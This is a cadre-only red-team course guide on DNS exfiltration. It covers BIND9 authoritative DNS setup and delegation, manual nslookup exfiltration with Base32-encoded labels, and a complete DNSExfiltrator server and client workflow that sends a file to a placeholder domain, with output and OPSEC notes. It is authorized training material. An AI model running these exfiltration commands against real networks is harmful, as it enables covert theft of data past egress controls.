---
id: EXT-003-CADRE
title: EXT-003 DNS Exfiltration Cadre Guide
type: course-extension-cadre-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-09-23
tags: [course-extension, dns, dns-exfiltration, red-team, cadre]
extension: EXT-003-dns-exfil
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-23
---

# EXT-003 — DNS Exfiltration Cadre Guide

> [!warning] Cadre-only
> This guide is not exported to students. It contains delivery decisions, real-world infrastructure context, and operational sections.

## 1. Delivery Intent

Use EXT-003 to teach DNS egress risk, authoritative DNS visibility, OPSEC tradeoffs, and rules-of-engagement discipline. Keep the tone red-team friendly but operationally governed: students should understand how the technique works, why it matters, where telemetry appears, and why authorization boundaries are non-negotiable.

## 2. Recommended Delivery Model

| Delivery mode | Recommended use                                                                  |
| ------------------------------ | -------------------------------------------------------------------------------- |
| Concept discussion | Safe default for most cohorts                                                    |
| Local `.test` lab | Preferred hands-on model                                                         |
| Real-world track demonstration | Cadre-only unless explicitly authorized by the course owner and engagement owner |
| Tool-assisted method | Instructor-only, and only in a closed lab with synthetic content                 |

Do not treat public DNS configuration as a routine student exercise. If public infrastructure is demonstrated, use organization-owned assets, documented change control, and synthetic data only.

## 3. When to Use the Extension

Use it when:

- the cohort has enough DNS foundation to understand recursive and authoritative behavior;
- the lab has a controlled DNS server and observable logs;
- the activity supports a broader red-team or egress-control learning objective;
- there is enough time for setup, observation, discussion, and cleanup; and
- students can reliably distinguish controlled testing from unauthorized data movement.

## 4. When Not to Use the Extension

Do not use it when:

- students may confuse the activity with permission to test public infrastructure;
- lab DNS routing is unclear;
- the environment may leak queries to public resolvers;
- synthetic labels and approved data have not been prepared;
- the cohort is behind schedule on required content;
- public registrar, cloud, or DNS provider access is not approved; or
- monitoring stakeholders have not approved the test window.

## 5. Instructor Decision Points

Before delivery, decide:

```text
Will this be discussion-only or hands-on?
Will students use only local `.test` queries?
Will students see DNS logs directly or receive instructor confirmation?
Will any public DNS concepts be demonstrated live?
What labels are approved?
What evidence should students capture?
What logs will be retained or deleted?
What is the stop-work trigger if DNS routing is unexpected?
```

## 6. Student Export Boundary

Student export may include:

```text
Concept overview
Approved-use boundary
Local `.test` lab workflow
Benign synthetic DNS queries
Log confirmation model
Troubleshooting
Cleanup
Evidence expectations
```

Student export must not include:

```text
Runnably complete tooling-assisted DNS transfer workflow
Unredacted client/server exfiltration commands
Real credential, token, or file-transfer examples
Instructions to bypass endpoint controls
Instructions to disguise public infrastructure
Unapproved public registrar, cloud, or DNS provider procedures
```

## 7. Cadre Source Material Reconciled into Extension Standard

## Purpose

This extension introduces DNS exfiltration as a red team course module for authorized adversary simulation, isolated cyber-range practice, and controlled assessment planning. In this guide, the term “exfiltration” is used only in the controlled training sense: demonstrating how DNS can be abused as an egress channel inside an approved lab or assessment scope.

This manual is dual-purpose:

- **Real-world track:** covers domain registration, hosted infrastructure, authoritative DNS, name-server delegation, glue records, DNS query logging, and the operational limitations of using public DNS infrastructure in an authorized red team engagement.
- **Local lab track:** implements the same learning objectives with `.test domains, lab-only DNS services, synthetic values, and local logs so students can practice safely without touching public DNS or real data.

>[!warning]
> This course is for authorized red team training only. Do not run these methods against any organization, network, resolver, registrar, cloud account, endpoint, or dataset unless that activity is explicitly covered by written authorization and rules of engagement.

## Learning Objectives

- Explain how authoritative DNS infrastructure can observe delegated subdomain lookups.
- Describe the DNS exfiltration method shown in the reference articles without treating it as an unsupervised tactic.
- Register and document a real-world training domain for authorized red team infrastructure planning.
- Configure the conceptual pieces of an authoritative DNS server used in the original setup method.
- Build a lab-only `.test` equivalent that does not require public DNS delegation.
- Practice benign DNS query generation and log review in a controlled lab.
- Identify where manual lookup, encoding, chunking, and tooling-assisted transfer fit in the attack chain.
- Explain operational limits, telemetry risks, and engagement guardrails for DNS-based egress testing.

## 0. What DNS Exfiltration Means

The Domain Name System (DNS) is the mechanism that turns human-readable domain names into IP addresses. In a normal lookup, a client asks a DNS resolver for the address of a domain such as `example.com`. In an enterprise environment, that resolver may be a router, gateway, dedicated DNS server, or domain controller. These resolvers handle requests for both internal names and external Internet domains.

When the resolver does not already have an answer in its local cache, it follows the DNS hierarchy to locate the authoritative source for the requested name. For example, a lookup for `example.com` may involve identifying the responsible servers for `.com`, then identifying the authoritative name servers for `example.com`, and finally querying one of those authoritative servers for the requested record. The resolver returns the answer to the original client and usually caches the result for a defined period so repeated lookups do not require the full resolution path every time.

DNS exfiltration abuses this normal resolution process as a covert data channel. In a real-world scenario, an operator who controls a domain and its authoritative name server can cause encoded data to appear inside DNS queries. A system inside the target environment may request a name such as `<encoded-data>.example.com`. The organization’s resolver attempts to resolve that name and eventually forwards the query to the authoritative name server controlled by the operator. The encoded value is therefore delivered as part of ordinary DNS resolution. The authoritative server may respond with a valid, fake, or otherwise controlled DNS answer while continuing to receive additional encoded fragments.

In an authorized red-team or course environment, this same concept should be practiced only with approved test data, defined scope, and controlled infrastructure. The real-world track demonstrates how public domain registration, authoritative DNS, and name-server delegation support the technique. The lab track implements the same learning objectives with local-only DNS zones, synthetic values, and lab-controlled logging so students can observe the behavior without using real data or unintentionally interacting with public infrastructure.

DNS exfiltration is operationally constrained by DNS label length, total query length, resolver behavior, caching, rate limits, and environmental telemetry. Large or unusual subdomains, repeated lookups to a single domain, abnormal query volume, high-entropy labels, and uncommon record patterns may all create visibility. In many environments, those indicators are observed only after the DNS queries have already been forwarded, which is why scope control and synthetic lab data are mandatory for course exercises.

> [!info]
> - DNS exfiltration can be difficult to protect against. Most methods of catching DNS exfiltration involve detecting suspicious domain name lookups, large DNS queries, or repeated requests for a specific domain name. All of these methods are reactionary, as the attacker has likely already received the encoded data by the time the detection systems have flagged the traffic as malicious.
> - DNS exfiltration tools can take countermeasures such as randomized domains, randomized response IPs, and chunking the data to be sent into smaller sections, as well as delaying how often it requests the domains. These methods can help an attacker bypass DNS exfiltration detection techniques.

## 1. Technique Overview

DNS translates names into resource records. A client normally asks a recursive resolver for a name. If the resolver does not already have the answer cached, it follows the DNS hierarchy until it reaches the authoritative name server for the requested domain.

DNS exfiltration abuses the query name itself. When an operator controls the authoritative name server for a domain, any lookup for a subdomain under that domain can be observed in the authoritative server logs. If a host inside a target network is able to cause lookups for names under the operator-controlled domain, the query labels can become a low-bandwidth outbound channel.

## 2. Authorized Use Statement

Use this workflow only inside an approved isolated environment, cyber range, or professional engagement. The rules of engagement must define:

- The exact domain names, lab zones, cloud accounts, and IP addresses in scope.
- Whether public DNS infrastructure may be used or whether only the local lab is allowed.
- Which systems may generate DNS queries.
- Which data is approved for testing.
- Whether endpoint controls may be modified, and by whom.
- Where DNS logs are stored.
- Who may view collected telemetry.
- When logs and lab artifacts must be deleted.

Do not use this guide to move real credentials, customer data, personal data, tokens, private keys, database exports, source code, or proprietary files through DNS.

## 3. Real-World Method

The manual includes the real-world method categories:

```text
Domain registration
Cloud server setup
BIND9 authoritative DNS setup
DNS query logging
Zone creation
Wildcard DNS record concept
Registrar glue record
Custom name-server delegation
Manual DNS lookup method
Base32 encoding concept
Chunking concept
DNSExfiltrator server role
DNSExfiltrator client role
PowerShell client component concept
Operational limitations and telemetry exposure
```

### 3.1 Tools and Services Covered

The following tools, platforms, or components are used:

```text
Porkbun                  Registrar example used
Linode                   Cloud server example used 
Kali Linux               Server operating system used
SSH                      Server access method
apt                      Linux package-management workflow
BIND9                    Authoritative DNS server
bind9utils               BIND utility package
dnsutils                 DNS troubleshooting package
named                    BIND service name
/etc/bind                BIND configuration path family
/var/log/named/query.log Example query-log destination
Porkbun Glue Records     Registrar-side glue-record workflow example
Custom nameserver        ns.<domain> style delegation
dig                      DNS lookup utility
PowerShell               Windows-side demonstration shell
Base32                   Encoding approach discussed for DNS-safe labels
DNSExfiltrator           Tool-assisted DNS exfiltration project
Invoke-DNSExfil.ps1      PowerShell-side client component discussed in the source
python3-venv             Python virtual environment support
pip                      Python dependency installation tool
zip/unzip                Archive handling in the source demonstration
```

## 4. Environment Tracks

### 4.1 Real-World Track

The real-world track models how to prepare public DNS infrastructure. This track is appropriate for instructor discussion, approved professional red team planning, and controlled infrastructure build-out when the engagement explicitly permits public DNS.

Example naming pattern:

```text
Training domain:        <approved-training-domain>
Name server host:       ns.<approved-training-domain>
Cloud server:           <approved-cloud-vps>
Authoritative DNS app:  BIND9
Query log path:         /var/log/named/query.log
Web presence:           https://<approved-training-domain>/
```

The real-world track should use a domain and cloud account owned by the course provider or assessment organization. Do not use personal accounts for client work unless that is explicitly approved.

### 4.2 Local `.test` Lab Track

The local track implements the same conceptual flow without public DNS, public registrars, or public cloud infrastructure. It uses a lab-only zone and local-only name resolution.

Example lab model:

```text
Lab zone:               training-dns.test
Authoritative DNS:      dns1.training-dns.test
Lab resolver:           resolver.training-dns.test
Student workstation:    student01.training-dns.test
Instructor host:        instructor.training-dns.test
Lab network:            10.10.50.0/24
DNS server IP:          10.10.50.10
Resolver IP:            10.10.50.11
```

## 5. Real-World Domain Registration and Web Presence

### 5.1 Registrar Selection

`Porkbun` is used as the registrar example. Any registrar used for a real engagement should support:

- MFA, preferably phishing-resistant MFA.
- Clear domain ownership records.
- Registrar lock.
- Custom name servers.
- Glue records.
- DNSSEC options.
- Change notifications.
- Organization billing.

Course record:

```text
Registrar:
Account owner:
MFA enabled:
Domain lock enabled:
Domain:
Expiration date:
Authorization reference:
```

### 5.2 Domain Name Selection

The first step in the real-world track is to use a domain that is owned and controlled by the course team or the authorized assessment organization. This domain will act as the parent domain for the authoritative DNS infrastructure used during the exercise.

>[!info]
> Real-world adversaries and authorized red-team operators may consider domain age, prior activity, web presence, and reputation categorization when preparing DNS infrastructure. A newly registered domain with no history may stand out in some environments, while a domain with a basic website and an expected category may behave more like normal Internet infrastructure. Public reputation and categorization services, such as Cisco Talos or OpenDNS, may therefore become part of the infrastructure-preparation discussion.
>
> In this course, this topic is included because students need to understand how DNS exfiltration infrastructure is prepared and why domain history can matter during an operation. These details must be applied only within the authorized real-world track or discussed conceptually in the lab track. They are not permission to disguise unauthorized activity, bypass policy, or operate outside the rules of engagement.

For professional red-team work, the domain should be registered, documented, and approved before use. The rules of engagement should identify the domain, registrar account owner, name-server configuration, logging location, retention requirements, and any restrictions on when or where it may be used.

A simple web presence may be configured for the domain so that it behaves like a normal registered domain during the engagement. This can be a basic holding page, course landing page, or internal training notice, depending on the assessment rules. The purpose is not to disguise unauthorized activity, but to ensure that the domain is properly owned, routable, and operational before it is used for DNS testing.

In some enterprise environments, domains used during assessments may need to be submitted for review, categorization, or allowlisting through approved organizational channels. Any such request should be coordinated with the engagement owner and documented in the authorization materials.


> [!warning]  
> Do not use domain reputation management, categorization requests, or web-hosting setup as a way to conceal unauthorized activity. In this course, these steps are included only to mirror the infrastructure-preparation phase of an authorized red-team operation. For the local lab track, use a lab-only zone such as `dns-course.test`, `rt-lab.test`, or another non-public training domain instead of a real registered domain.

Recommended pattern:

```text
<organization-or-course>-dns-training.<tld>
```

Avoid domains that impersonate vendors, clients, brands, employees, internal systems, or government services unless an adversary-simulation objective explicitly authorizes that scenario.

>[!note]
> Real-world domain age, category, and reputation can affect whether DNS activity attracts attention. Discuss this as an OPSEC and engagement-planning topic. Do not frame domain reputation work as a way to bypass client controls unless the rules of engagement explicitly include that test objective.

### 5.3 Benign Web Hosting

A simple website can be created for the test domain. In a course setting, use a benign landing page that explains ownership and purpose.

Suggested landing page text:

```text
Authorized DNS Training Domain

This domain is owned by <ORGANIZATION OR COURSE PROVIDER> and is used for authorized DNS security training and red team infrastructure exercises. No real secrets, credentials, customer data, personal data, or production files should be sent to this domain.

Contact: <SECURITY OR TRAINING CONTACT>
```


## 6. Real-World Cloud Server Setup

### 6.1 Server Role

In the source setup, the cloud server acts as the authoritative name server for the controlled domain. Hosting example can be a Linode Nanode instance with Kali Linux. Equivalent infrastructure may be used when approved.

Server record:

```text
Cloud provider:
Instance name:
Operating system:
Public IP:
SSH access method:
Firewall policy:
Authorized operator(s):
Build date:
Teardown date:
```

### 6.2 Initial Access and Update
During server creation, set a strong root password and enable SSH key authentication if your lab or engagement workflow uses key-based access. This is a basic hardening step, but it is worth documenting because the DNS server is part of the authorized exercise infrastructure.

After provisioning the server, access it using the approved method and update package metadata.

```bash
ssh <authorized-user>@<server-ip>
sudo apt update
```

### 6.3 Install BIND9 and DNS Utilities

The source setup installs BIND9 and related DNS utilities.

```bash
sudo apt install -y bind9 bind9utils dnsutils
```

### 6.4 BIND Options and Logging

The source method enables authoritative DNS service and query logging. 

```bash
sudo nano /etc/bind/named.conf.options
```

Example authoritative DNS options pattern:

```text
options {
    directory "/var/cache/bind";
    
    // Listen on all interfaces
    listen-on { any; };
    listen-on-v6 { any; };
    
    // Allow all queries
    allow-query { any; };
    
    // Disable recursion for security
    recursion no;
    
    // Disable DNSSEC for simplicity
    dnssec-validation no;
    
    // Increase query log size
    max-cache-size 128M;
    
    // Allow large DNS packets
    max-udp-size 4096;
    
    // Add query logging
    querylog yes;
};

// Configure logging
logging {
    channel query_log {
        file "/var/log/named/query.log" versions 3 size 10m;
        severity debug 3;
        print-time yes;
        print-category yes;
        print-severity yes;
    };
    
    channel general_log {
        file "/var/log/named/general.log" versions 3 size 5m;
        severity info;
        print-time yes;
        print-category yes;
        print-severity yes;
    };
    
    category queries { query_log; };
    category default { general_log; };
    category security { general_log; };
};
```

>[!warning]
> `allow-query { any; };` and public authoritative DNS exposure are appropriate only when the server is intentionally serving an approved public domain. Do not use this configuration for an internal recursive resolver.

### 6.5 Log Directory

Create the log directory and set permissions for the BIND service account.

```bash
sudo mkdir -p /var/log/named
sudo chown bind:bind /var/log/named
sudo chmod 775 /var/log/named
```

### 6.6 Zone Configuration

The source method defines a master zone for the controlled domain.

```bash
sudo nano /etc/bind/named.conf.test
```

Template:

```text
zone "<approved-training-domain>" {
    type master;
    file "/etc/bind/zones/db.<approved-training-domain>";
    allow-transfer { none; };
    allow-update { none; };
};
```

Create the zone directory:

```bash
sudo mkdir -p /etc/bind/zones
```

Create the zone file:

```bash
sudo nano /etc/bind/zones/db.<approved-training-domain>
```

Template:

```text
$TTL    86400
@       IN      SOA     ns.<approved-training-domain>. admin.<approved-training-domain>. (
                        <SERIAL>        ; Serial
                        3600            ; Refresh
                        1800            ; Retry
                        604800          ; Expire
                        86400 )         ; Negative Cache TTL
;
; Name server
@       IN      NS      ns.<approved-training-domain>.

; Name-server address
ns      IN      A       <APPROVED_PUBLIC_SERVER_IP>

; Main web record
@       IN      A       <APPROVED_PUBLIC_SERVER_IP>

; Wildcard record used in the source method to answer arbitrary subdomains
*       IN      A       <APPROVED_PUBLIC_SERVER_IP>
```

>[!warning]
> The wildcard record allows arbitrary subdomain lookups to produce an answer and be logged. In a real engagement, document this explicitly because it can create high-volume logs and may capture unexpected query names.

### 6.7 Validate and Restart BIND

Check the configuration and restart the service.

```bash
sudo named-checkconf
sudo named-checkzone <approved-training-domain> /etc/bind/zones/db.<approved-training-domain>
sudo systemctl restart named
sudo systemctl status named --no-pager
```

Local validation:

```bash
dig @localhost <approved-training-domain>
```

Log validation:

```bash
sudo tail -f /var/log/named/query.log
```

## 7. Registrar Glue Record and Name-Server Delegation

### 7.1 Glue Record Purpose

One of the initial steps is to create a glue record so the registrar knows the IP address for the name server host under the same domain. This is commonly required when the domain delegates to `ns.<domain>`.

Record:

```text
Glue host:       ns.<approved-training-domain>
Glue address:    <APPROVED_PUBLIC_SERVER_IP>
Registrar:       <APPROVED_REGISTRAR>
Change ticket:   <CHANGE OR ENGAGEMENT REFERENCE>
```

### 7.2 Name-Server Delegation

After the glue record exists, configure the domain’s authoritative name server entry at the registrar.

```text
Nameserver 1:    ns.<approved-training-domain>
Nameserver 2:    <optional-second-approved-nameserver>
```

### 7.3 Delegation Validation

Use benign validation queries only.

```bash
dig NS <approved-training-domain>
dig @<APPROVED_PUBLIC_SERVER_IP> healthcheck.<approved-training-domain>
```

Do not place sensitive data in validation queries.

## 8. Manual DNS Exfiltration Method

### 8.1 Method Concept

Small amounts of approved test data can be demonstrated with a manual DNS lookup by placing the synthetic value inside a subdomain of the operator-controlled domain. For example, to demonstrate the technique with fictional training data, the value `Jane Doe, 324-212-8934` could be represented as a DNS-safe label such as `janedoe-3242128934.<authorized-domain>`.

This illustrates the core behavior: the internal resolver attempts to resolve the full name, and the embedded value appears in the query received by the authoritative DNS server for the controlled domain. In course exercises, use only fictional or pre-approved synthetic values, never real employee data, credentials, tokens, customer records, or other sensitive information.

Conceptual pattern:

```text
<DATA-LABEL>.<approved-training-domain>
```

Safe course flow:

```powershell
nslookup janedoe-3242128934.<authorized-domain>


Server:  <REDACTED>
Address:  <REDACTED>

Non-authoritative answer:
Name:    <REDACTED>
Address:  <REDACTED>
```

### 8.2 Observing the Query in `query.log`

On the authoritative DNS server, monitor the BIND query log while the lab client performs the approved synthetic lookup:

```bash
tail -f /var/log/named/query.log
```

When the request reaches the authoritative DNS server, the embedded value appears as part of the queried hostname. A redacted example is shown below:
```bash
14-May-2026 14:50:37.567 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: janedoe-3242128934.<authorized-domain> IN A

14-May-2026 14:50:37.639 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: janedoe-3242128934.<authorized-domain> IN A
```

### 8.4 Method Limits

DNS query labels have character and length restrictions. DNS also does not preserve case in the way required by some encodings. The source article discusses Base32 because it uses DNS-compatible characters and is case-insensitive.

Operational notes:

- DNS label length and full-name length limit how much data can fit in one lookup.
- Long or random-looking labels are high-signal telemetry.
- Repeated queries to one controlled domain can be obvious in resolver or authoritative logs.
- Recursive resolver caching can affect repeated test behavior.
- Some environments force DNS through internal resolvers, DNS proxies, DoH gateways, or filtering platforms.

## 9. Encoding and Chunking Concept

### 9.1 Why Encoding Is Discussed
Arbitrary strings may contain characters that are not valid in DNS labels. Encoding converts data into a restricted alphabet that can fit into DNS names.

Conceptual flow:

```text
input data -> DNS-safe encoding -> label-sized chunks -> DNS queries -> authoritative logs -> decode/reconstruct
```


PowerShell does not include a native Base32 encoder by default. For this technique, Base32 is useful because it converts data into characters that are safe to place inside DNS labels. In a course lab, this can be handled by defining a small helper function that takes an approved synthetic string and returns a DNS-safe encoded value.

```powershell
function ConvertTo-Base32 {
    param(
        [Parameter(Mandatory=$true, ValueFromPipeline=$true)]
        [string]$InputString
    )
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($InputString)
    $alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
    $binaryString = -join ($bytes | ForEach-Object { 
        [Convert]::ToString($_, 2).PadLeft(8, '0') 
    })
    $chunks = [regex]::Matches($binaryString, '.{1,5}') | ForEach-Object {
        $_.Value.PadRight(5, '0').Substring(0,5)
    }
    $base32 = -join ($chunks | ForEach-Object { 
        $alphabet[[Convert]::ToInt32($_, 2)] 
    })
    return $base32
}
```

After the helper function is defined, the lab can use it to encode a fictional or pre-approved test value and observe how that encoded value would appear in a DNS-safe format. Any step that reads real files, automates DNS transmission, or reconstructs transferred content should remain limited to authorized course scenarios and use synthetic data only.

### 9.2 Encoding Example
This example uses the helper function to encode approved synthetic test data and embed the resulting Base32 value into a DNS query.

```powershell
PS C:\WINDOWS\system32> function ConvertTo-Base32 {
>>     param(
>>         [Parameter(Mandatory=$true, ValueFromPipeline=$true)]
>>         [string]$InputString
>>     )
>>     $bytes = [System.Text.Encoding]::UTF8.GetBytes($InputString)
>>     $alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
>>     $binaryString = -join ($bytes | ForEach-Object {
>>         [Convert]::ToString($_, 2).PadLeft(8, '0')
>>     })
>>     $chunks = [regex]::Matches($binaryString, '.{1,5}') | ForEach-Object {
>>         $_.Value.PadRight(5, '0').Substring(0,5)
>>     }
>>     $base32 = -join ($chunks | ForEach-Object {
>>         $alphabet[[Convert]::ToInt32($_, 2)]
>>     })
>>     return $base32
>> }
PS C:\WINDOWS\system32> ConvertTo-Base32 'janedoe-3242128934'
NJQW4ZLEN5SS2MZSGQZDCMRYHEZTI

PS C:\WINDOWS\system32> nslookup NJQW4ZLEN5SS2MZSGQZDCMRYHEZTI.<authorized-domain>


Server:  <REDACTED>
Address:  <REDACTED>

Non-authoritative answer:
Name:    njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain>
Address:  <REDACTED>
```

On the authoritative DNS server, the query appears in `query.log` with the Base32-encoded value embedded in the requested hostname. Because Base32 encoding is reversible, the original synthetic value can be recovered by decoding the captured label.

```bash
tail -f /var/log/named/query.log
```

```bash
14-May-2026 14:50:37.567 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain> IN A

14-May-2026 14:50:37.639 queries: info:
  client [LAB-RESOLVER-IP]#[SOURCE-PORT]:
  query: njqw4zlen5ss2mzsgqzdcmryhezti.<authorized-domain> IN A
```

The encoded DNS label can then be Base32-decoded to recover the original synthetic training value:
```bash
echo -n njqw4zlen5ss2mzsgqzdcmryhezti | tr '[:lower:]' '[:upper:]' | base32 -d
janedoe-3242128934
```

## 10. Tooling-Assisted DNS Exfiltration Method

### 10.1 Tool Role

While manually embedding small values into DNS queries is straightforward, transferring larger datasets or files is considerably more complex. The data must first be encoded, divided into DNS-compatible chunks, and transmitted across multiple queries. On the receiving side, the individual chunks must be collected, reassembled in the correct order, and decoded to recover the original content. Rather than implementing this workflow manually, operators commonly use purpose-built tools that automate the encoding, chunking, transmission, and reconstruction process.

### 10.2 Server-Side Preparation

Before starting the DNSExfiltrator server, stop the existing BIND service so that DNSExfiltrator can bind directly to UDP/TCP port 53.

```bash
sudo systemctl stop named
```

Next, download the DNSExfiltrator project. This guide uses the maintained Python 3 fork by `rkbennett`.

```bash
git clone https://github.com/rkbennett/DNSExfiltrator
```

Create a dedicated Python virtual environment for the project. If the Python virtual environment package is not already installed, install it first.

```bash
sudo apt install python3-venv
```

Change into the project directory, create the virtual environment, and activate it.

```bash
cd DNSExfiltrator
python3 -m venv .venv
source .venv/bin/activate
```

Install the required Python dependencies.

```bash
pip install -r requirements.txt
```

Once the environment has been prepared, start the DNSExfiltrator server and specify the authorized domain and server password.

```bash
python3 dnsexfiltrator.py -d <authorized-domain> -p <password>
```

Example:

```text
(.venv)─(root㉿kali)-[~/DNSExfiltrator]
└─# python3 dnsexfiltrator.py -d <authorized-domain> -p <password>
[*] DNS server listening on port 53
```

The server is now listening for DNS queries directed to the configured authoritative domain. As encoded query fragments are received, the server collects them and prepares the transmitted data for reconstruction.

### 10.3 Client-Side Preparation from the Source Method

On the client system, where the approved training data resides, download the same DNSExfiltrator project used on the server. For Windows-based examples, the primary component is the `Invoke-DNSExfil.ps1` PowerShell script, although the complete repository may also be downloaded if required for the exercise.

During authorized engagements, the ability to execute PowerShell scripts like `Invoke-DNSExfil.ps1` depends on the target environment's security controls, execution policies, and organizational restrictions. This guide assumes the script is executed only within an isolated lab or an environment where its use has been explicitly authorized by the rules of engagement.

>[!info]
> In real-world operations, adversaries rarely rely on publicly available tooling exactly as released. Public scripts are often modified, reimplemented, or otherwise adapted to fit the operational environment, particularly when endpoint security products identify known tools. Likewise, authorized red-team operators may develop custom implementations or make engagement-specific modifications when permitted by the rules of engagement. Techniques for bypassing security controls, evading endpoint protection, or modifying tooling to avoid detection are outside the scope of this course and are not covered in this manual.

Before using the client component, dot-source the `Invoke-DNSExfil.ps1` script to make its functions available in the current PowerShell session.

```powershell
. .\Invoke-DNSExfil.ps1
```

For this demonstration, the client contains a benign training file that needs to be transferred using only DNS traffic. This scenario illustrates an environment where traditional outbound connectivity is unavailable or restricted, while DNS resolution remains functional.

The following example demonstrates the DNSExfiltrator workflow using an approved training file, an authorized domain, and a shared password.

```powershell
PS C:\Users\Administrator> DNSExfiltrator -filepath .\benign_file.txt `
>> -domainName <authorized-domain> `
>> -password <password> `
>> -useBase32

[*] Compressing (ZIP) the [.\benign_file.txt] file in memory
0

[*] Encrypting the ZIP file with password [<password>]
[*] Encoding the data with Base32
[*] Total size of data to be transmitted: [] bytes
[+] Maximum data exfiltrated per DNS request (chunk max size): [227] bytes
[+] Number of chunks: [2]
[*] Sending 'init' request

Name      : init.<BASE32-INITIALIZATION-DATA>.base32.<authorized-domain>
QueryType : TXT
TTL       : 0
Section   : Answer
Strings   : {OK}

OK

[*] Sending data...

<BASE32-ENCODED-DATA-CHUNK-1>
<BASE32-ENCODED-DATA-CHUNK-2>

[*] DONE!
```
### 10.4 File Receipt and Reconstruction

On the server side, DNSExfiltrator receives the initialization request, identifies that Base32 encoding is being used, collects the transmitted chunks, and writes the reconstructed ZIP archive to disk.

```bash
[*] DNS server listening on port 53
QNAME: init.<BASE32-INITIALIZATION-DATA>.base32.<authorized-domain>.
[+] Data was encoded using Base32
[+] Receiving file [b'benign_file.txt'] as a ZIP file in [2] chunks

QNAME: 0.<BASE32-ENCODED-DATA-CHUNK-1>.<authorized-domain>.
QNAME: 1.<BASE32-ENCODED-DATA-CHUNK-2>.<authorized-domain>.

[============================================================] 100.0%    Receiving file

[+] Decrypting using password [<password>] and saving to output file [b'benign_file.txt.zip']
[+] Output file [b'benign_file.txt.zip'] saved successfully
```

Finally, verify that the reconstructed archive has been received successfully, extract its contents, and confirm that the recovered file matches the original approved training file.

```bash
(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# ls *.zip
benign_file.txt.zip

(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# unzip benign_file.txt.zip

Archive:  benign_file.txt.zip
  inflating: benign_file.txt

(.venv)─(kali㉿kali)-[~/DNSExfiltrator]
└─# cat benign_file.txt

This is a benign training file used for the DNS exfiltration lab.

The purpose of this file is to demonstrate:
- Base32 encoding
- DNS query chunking
- Server-side reconstruction

Lab ID: DNS-EXFIL-001
Status: Training Data Only
```

### 10.5 Method Limits

Tooling-assisted DNS transfer is still constrained by DNS behavior and operational telemetry:

- It is low bandwidth compared with normal file-transfer channels.
- Large transfers require many DNS queries.
- Query length, label length, and resolver behavior constrain reliability.
- Internal resolvers, egress controls, DNS proxies, DoH policy, or filtering may interrupt the path.
- Endpoint scripting controls may prevent the client component from running.
- The generated query pattern may be visible in recursive resolver logs, authoritative logs, endpoint telemetry, and network sensors.

## 11. Local `.test` Lab Implementation

### 11.1 Lab Design

The `.test` lab keeps the method inside an isolated range. The lab does not require domain registration, glue records, or public DNS. Students observe the same DNS-query-to-authoritative-log relationship with synthetic names.

Lab topology:

```text
Network:              10.10.50.0/24
DNS server:           10.10.50.10, dns1.training-dns.test
Resolver:             10.10.50.11, resolver.training-dns.test
Student workstation:  10.10.50.101, student01.training-dns.test
Instructor host:      10.10.50.20, instructor.training-dns.test
Log host:             10.10.50.30, log1.training-dns.test
Zone:                 training-dns.test
```

### 11.2 Local BIND Install

On the lab DNS server:

```bash
sudo apt update
sudo apt install -y bind9 bind9utils dnsutils
```

### 11.3 Local BIND Options

Use local-only listener and local-only query policy.

```bash
sudo nano /etc/bind/named.conf.options
```

```text
options {
    directory "/var/cache/bind";

    listen-on { 10.10.50.10; 127.0.0.1; };
    listen-on-v6 { none; };

    allow-query { 10.10.50.0/24; localhost; };
    recursion no;
    dnssec-validation no;
    querylog yes;
};

logging {
    channel query_log {
        file "/var/log/named/query.log" versions 3 size 10m;
        severity debug 3;
        print-time yes;
        print-category yes;
        print-severity yes;
    };

    category queries { query_log; };
};
```

Create the log directory:

```bash
sudo mkdir -p /var/log/named
sudo chown bind:bind /var/log/named
sudo chmod 775 /var/log/named
```

### 11.4 Local Zone Configuration

```bash
sudo nano /etc/bind/named.conf.test
```

```text
zone "training-dns.test" {
    type master;
    file "/etc/bind/zones/db.training-dns.test";
    allow-transfer { none; };
    allow-update { none; };
};
```

Create the zones directory:

```bash
sudo mkdir -p /etc/bind/zones
```

Create the zone file:

```bash
sudo nano /etc/bind/zones/db.training-dns.test
```

```text
$TTL    300
@       IN      SOA     dns1.training-dns.test. admin.training-dns.test. (
                        2026081401      ; Serial
                        300             ; Refresh
                        300             ; Retry
                        3600            ; Expire
                        300 )           ; Negative Cache TTL
;
@       IN      NS      dns1.training-dns.test.
dns1    IN      A       10.10.50.10
resolver IN     A       10.10.50.11
student01 IN    A       10.10.50.101
instructor IN   A       10.10.50.20
log1    IN      A       10.10.50.30
healthcheck IN  A       10.10.50.10
*.lab   IN      A       10.10.50.10
```

>[!note]
> The `*.lab.training-dns.test` wildcard gives the instructor a safe namespace for synthetic lab labels without creating a public collection point.

Validate and restart:

```bash
sudo named-checkconf
sudo named-checkzone training-dns.test /etc/bind/zones/db.training-dns.test
sudo systemctl restart named
sudo systemctl status named --no-pager
```

### 11.5 Lab Query Validation

On the lab DNS server:

```bash
dig @localhost healthcheck.training-dns.test
```

On the student workstation:

```bash
dig @10.10.50.10 healthcheck.training-dns.test
```

Windows student workstation:

```powershell
Resolve-DnsName healthcheck.training-dns.test -Server 10.10.50.10
```

Observe logs on the lab DNS server:

```bash
sudo tail -f /var/log/named/query.log
```

### 11.6 Safe Synthetic Labels

Use benign labels that identify the lab action rather than carrying data.

Allowed examples:

```text
module01.lab.training-dns.test
student01-check.lab.training-dns.test
range-smoke-test.lab.training-dns.test
healthcheck.training-dns.test
```

## 12. OPSEC and Detection Notes

This section is written for red team course planning, not as blue-team procedure.

### 12.1 Visibility Points

DNS exfiltration methods can create artifacts at multiple points:

- Workstation shell history or script-block logging.
- Endpoint process creation telemetry.
- DNS client cache.
- Local resolver logs.
- Recursive resolver logs.
- Authoritative DNS logs.
- Network packet metadata.
- Firewall or DNS proxy logs.
- Cloud provider logs.
- Registrar change history.
- BIND service logs.

